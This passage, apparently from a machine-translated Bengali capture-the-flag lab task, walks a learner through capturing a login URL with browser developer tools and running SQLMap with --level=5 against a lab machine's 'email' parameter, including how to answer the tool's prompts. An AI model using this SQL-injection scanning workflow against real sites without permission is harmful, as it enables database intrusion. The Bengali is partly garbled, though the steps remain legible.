যেমন তারা আগের টাস্কের website এ ছিল। সঙ্গে URL পরীক্ষা করতে
SQLMap, আমাদের GET parameters সহ URL থাকা দরকার।</p><p>সুতরাং, সম্পূর্ণ পেতে URL এর সাথে সাথে GET parameters, আমাদের রাইট-ক্লিক করতে হবে login পৃষ্ঠা এবং পরিদর্শন ক্লিক করুন option (the process থেকে সামান্য পরিবর্তিত হতে পারে browser থেকে browser) এখান থেকে, আমাদের নির্বাচন করতে হবে
দ Network ট্যাব; তারপর আমাদের করতে হবে <span>username এবং password fields-এ কিছু পরীক্ষা credentials লিখুন এবং login button ক্লিক করুন, </span><span>এবং আমরা GET request দেখতে সক্ষম হব। সেই request-এ ক্লিক করুন এবং আমরা সম্পূর্ণ GET request দেখতে পাব।
parameters সহ। আমরা এই সম্পূর্ণ URL অনুলিপি করতে পারি এবং SQLMap এর সাথে এটি ব্যবহার করতে পারি
এটির ভিতরে SQL ইনজেকশন vulnerabilities এবং exploit আবিষ্কার করার সরঞ্জাম
এটা সম্পূর্ণ request নীচের স্ক্রিনশটে দেখানো হয়েছে:</span></p><p><img alt="The in-browser tools in the website that allow us to see the URL with parameters." src="https://cdn-images.tryhackme.com/user-uploads/6645aa8c024f7893371eb7ac/room-content/6645aa8c024f7893371eb7ac-1728644607260.png"/></p><p><b>দ্রষ্টব্য:</b> আপনি যদি উপরের process দ্বারা URL এক্সট্র্যাক্ট করতে না পারেন, আপনি নীচে থেকে এটি কপি করতে পারেন:</p><p><code>http://MACHINE_IP/ai/includes/user_login?email=test&amp;password=test</code></p><p>এই URL-এ আগের টাস্কে আলোচনা করা commands চালান এবং এই টাস্কে প্রদত্ত প্রশ্নের উত্তর দিন। এছাড়াও, একক উদ্ধৃতির মধ্যে আপনার URL অন্তর্ভুক্ত করতে ভুলবেন না <code>'</code>. এটি terminal এর মতো বিশেষ অক্ষরগুলির সাথে ত্রুটিগুলি এড়ানোর জন্য <code>?</code>.</p><p><b>গুরুত্বপূর্ণ নোট:</b> আপনি সাধারণ স্ক্যান দ্বারা ফলাফল নাও পেতে পারেন; যোগ করুন <code>--level=5</code> গভীরভাবে স্ক্যান করার জন্য আপনার commands শেষে। দ্বিতীয়ত, commands চালানোর সময়, টুলটি আপনাকে কিছু প্রশ্ন করতে পারে; স্ক্যানটি মসৃণভাবে চালানোর জন্য নিম্নরূপ তাদের প্রতিক্রিয়া নিশ্চিত করুন:</p><ul><li>দেখে মনে হচ্ছে ব্যাক-এন্ড DBMS হল 'MySQL'৷ আপনি কি অন্যান্য DBMS-এর জন্য নির্দিষ্ট পরীক্ষার পেলোডগুলি এড়িয়ে যেতে চান? [Y/n]: <code>y</code></li><li>অবশিষ্ট পরীক্ষার জন্য, আপনি কি 'MySQL'-এর জন্য প্রদত্ত ঝুঁকি (1) মান প্রসারিত করার জন্য সমস্ত পরীক্ষা অন্তর্ভুক্ত করতে চান? [Y/n]: <code>y</code></li><li>NULL মানগুলির সাথে ইনজেকশন শোষণযোগ্য নয়। আপনি কি option '--union-char'-এর জন্য একটি এলোমেলো পূর্ণসংখ্যা মান দিয়ে চেষ্টা করতে চান? [Y/n]: <code>y</code></li><li>GET parameter 'email' ঝুঁকিপূর্ণ। আপনি কি অন্যদের পরীক্ষা চালিয়ে যেতে চান (যদি থাকে)? [y/N]: <code>n</code></li></ul></div>
